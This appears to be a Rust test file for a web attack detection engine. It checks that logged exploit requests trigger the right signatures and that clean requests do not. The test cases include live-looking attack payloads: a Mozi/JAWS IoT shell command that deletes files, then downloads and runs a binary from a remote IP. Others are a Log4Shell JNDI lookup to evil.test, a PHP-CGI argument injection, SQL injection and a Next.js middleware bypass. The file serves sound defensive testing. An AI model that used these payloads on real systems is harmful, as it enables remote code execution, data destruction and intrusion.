use axum::http::{HeaderMap, Method, Uri};
use obwg_attack_analyzer::sigdb::{
    builtin::builtin_signatures, CompiledSignatureDb, Confidence, MatchedStage, NormalizeScratch,
    Severity, SigMode, SignatureDbHandle, SignatureDef, StackProfile,
};

#[test]
fn test_builtin_real_log_vectors_and_exclusions() {
    let db = CompiledSignatureDb::compile(&builtin_signatures(), StackProfile::Generic);
    let mut scratch = NormalizeScratch::with_capacity(256, 256);

    let cases: &[(&str, Method, &str, &[(&str, &str)], Option<&str>)] = &[
        (
            "Percona PMM CVE-2023-34409",
            Method::POST,
            "/graph/%2e%2e/v1/management/Actions/Get",
            &[],
            Some("SIG-KEV-2023-34409"),
        ),
        (
            "NemesIIS CVE-2026-142748",
            Method::GET,
            "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub",
            &[],
            Some("SIG-KEV-2026-142748"),
        ),
        (
            "SQLi EXTRACTVALUE",
            Method::GET,
            "/pay_systems/arbital/sberbank?action=payment&number=115296%27+AND+EXTRACTVALUE(1,2)",
            &[],
            Some("SIG-CRS-942100"),
        ),
        (
            "PHP-CGI double-encoded %25AD CVE-2024-4577",
            Method::POST,
            "/index.php?%25ADd+allow_url_include%3D1+%25ADd+auto_prepend_file%3Dphp",
            &[],
            Some("SIG-KEV-2024-4577"),
        ),
        (
            "PHPUnit CVE-2017-9841",
            Method::GET,
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            &[],
            Some("SIG-KEV-2017-9841"),
        ),
        (
            "TBK DVR CVE-2024-3721",
            Method::POST,
            "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos",
            &[],
            Some("SIG-KEV-2024-3721"),
        ),
        (
            "Netgear CVE-2024-12847",
            Method::GET,
            "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=wget",
            &[],
            Some("SIG-KEV-2024-12847"),
        ),
        (
            "WP SCCP CVE-2021-24931",
            Method::GET,
            "/wp-admin/admin-ajax.php?action=ays_sccp_results_export_file&sccp_id=1",
            &[],
            Some("SIG-CVE-2021-24931"),
        ),
        (
            "JAWS/Mozi IoT RCE",
            Method::GET,
            "/shell?cd+/tmp;rm+-rf+*;wget+130.12.183.210/jaws;sh+/tmp/jaws",
            &[],
            Some("SIG-IOT-JAWS-01"),
        ),
        (
            "PHP backup .php.bak",
            Method::GET,
            "/config.php.bak",
            &[],
            Some("SIG-HTTP-BAK-01"),
        ),
        (
            "PHP backup .php.inc",
            Method::GET,
            "/app/controllers/pay_systems/sberbank_webhook.php.inc",
            &[],
            Some("SIG-HTTP-BAK-01"),
        ),
        (
            "HTTP CONNECT Open-Proxy",
            Method::CONNECT,
            "example.com:443",
            &[],
            Some("SIG-HTTP-CONNECT"),
        ),
        (
            "React2Shell Next-Action",
            Method::POST,
            "/",
            &[("next-action", "40a1b2c3")],
            Some("SIG-KEV-2025-55182"),
        ),
        (
            "Next.js Middleware Bypass CVE-2025-29927",
            Method::GET,
            "/admin",
            &[("x-middleware-subrequest", "middleware:middleware:middleware")],
            Some("SIG-KEV-2025-29927"),
        ),
        (
            "Log4Shell JNDI Header",
            Method::GET,
            "/",
            &[("user-agent", "${jndi:ldap://evil.test/x}")],
            Some("SIG-KEV-2021-44228"),
        ),
        (
            "Clean Git /src/ exclusion",
            Method::GET,
            "/org/repo/src/main/wp-login.php",
            &[],
            None,
        ),
        (
            "Clean REST API request",
            Method::GET,
            "/api/v1/users/profile?tab=settings&page=2",
            &[("user-agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X)")],
            None,
        ),
    ];

    for (label, method, uri_str, hdrs, expected_id) in cases {
        let mut h = HeaderMap::new();
        for (k, v) in *hdrs {
            h.insert(
                axum::http::HeaderName::from_bytes(k.as_bytes()).unwrap(),
                v.parse().unwrap(),
            );
        }
        let (path, query) = match uri_str.split_once('?') {
            Some((p, q)) => (p.as_bytes(), q.as_bytes()),
            None => (uri_str.as_bytes(), &[][..]),
        };
        let got = db.inspect_raw(method, path, query, &h, &[], &mut scratch);
        assert_eq!(
            got.as_ref().map(|m| m.meta.id.as_str()),
            *expected_id,
            "case failed: {label} (uri={uri_str}, got={:?})",
            got.map(|m| (m.meta.id.clone(), m.stage))
        );
    }

    // Also test via axum::http::Uri path
    let uri: Uri = "/.env".parse().unwrap();
    let hit = db
        .inspect_http(&Method::GET, &uri, &HeaderMap::new(), &[], &mut scratch)
        .unwrap();
    assert_eq!(hit.meta.id, "SIG-ENV-001");
    assert_eq!(hit.stage, MatchedStage::ExactPath);
}

#[test]
fn test_stack_profile_pruning_cost_gate_and_hot_reload() {
    let mut defs = builtin_signatures();
    // Add a bad short-anchor rule -> MUST be quarantined by Cost Gate
    defs.push(SignatureDef {
        id: "BAD-SHORT".into(),
        name: "Too short anchor".into(),
        category: "bad".into(),
        source: "nuclei".into(),
        cve_ids: vec![],
        in_cisa_kev: false,
        severity: Severity::Low,
        confidence: Confidence::Low,
        weight: 1,
        mode: SigMode::Audit,
        stack_profiles: vec![],
        methods: vec![],
        exact_methods: vec![],
        headers_present: vec![],
        path_exact: vec![],
        backup_ext: vec![],
        path_prefix: vec![],
        uri_anchors: vec!["a/".into()], // < 4 bytes!
        query_anchors: vec![],
        header_anchors: vec![],
        body_anchors: vec![],
        regex_verify: None,
        require_also: None,
        path_exclusions: vec![],
        status_code: 200,
        content_type: "text/plain".into(),
        decoy_body: String::new(),
    });

    // Add a PHP-only rule -> pruned on NodejsNextjs profile!
    defs.push(SignatureDef {
        id: "PHP-ONLY-CVE".into(),
        name: "PHP Only CVE".into(),
        category: "php".into(),
        source: "nuclei".into(),
        cve_ids: vec!["CVE-2026-99999".into()],
        in_cisa_kev: false,
        severity: Severity::High,
        confidence: Confidence::High,
        weight: 50,
        mode: SigMode::InstantBan,
        stack_profiles: vec![StackProfile::PhpCms],
        methods: vec![],
        exact_methods: vec![],
        headers_present: vec![],
        path_exact: vec![],
        backup_ext: vec![],
        path_prefix: vec![],
        uri_anchors: vec!["/legacy-php-plugin-xyz".into()],
        query_anchors: vec![],
        header_anchors: vec![],
        body_anchors: vec![],
        regex_verify: None,
        require_also: None,
        path_exclusions: vec![],
        status_code: 403,
        content_type: "text/plain".into(),
        decoy_body: String::new(),
    });

    let db_node = CompiledSignatureDb::compile(&defs, StackProfile::NodejsNextjs);
    assert_eq!(db_node.stats.quarantined_short_anchor, 1);
    assert!(db_node.stats.pruned_by_profile >= 1);

    let handle = SignatureDbHandle::new(db_node);
    let mut scratch = NormalizeScratch::with_capacity(128, 128);
    assert!(handle
        .load()
        .inspect_raw(
            &Method::GET,
            b"/legacy-php-plugin-xyz",
            b"",
            &HeaderMap::new(),
            &[],
            &mut scratch
        )
        .is_none());

    // Hot-reload to PhpCms profile -> rule is now active!
    let db_php = CompiledSignatureDb::compile(&defs, StackProfile::PhpCms);
    handle.swap(db_php);
    let active_db = handle.load();
    let hit = active_db
        .inspect_raw(
            &Method::GET,
            b"/legacy-php-plugin-xyz",
            b"",
            &HeaderMap::new(),
            &[],
            &mut scratch,
        )
        .expect("should hit after hot-reload to PhpCms");
    assert_eq!(hit.meta.id, "PHP-ONLY-CVE");
}
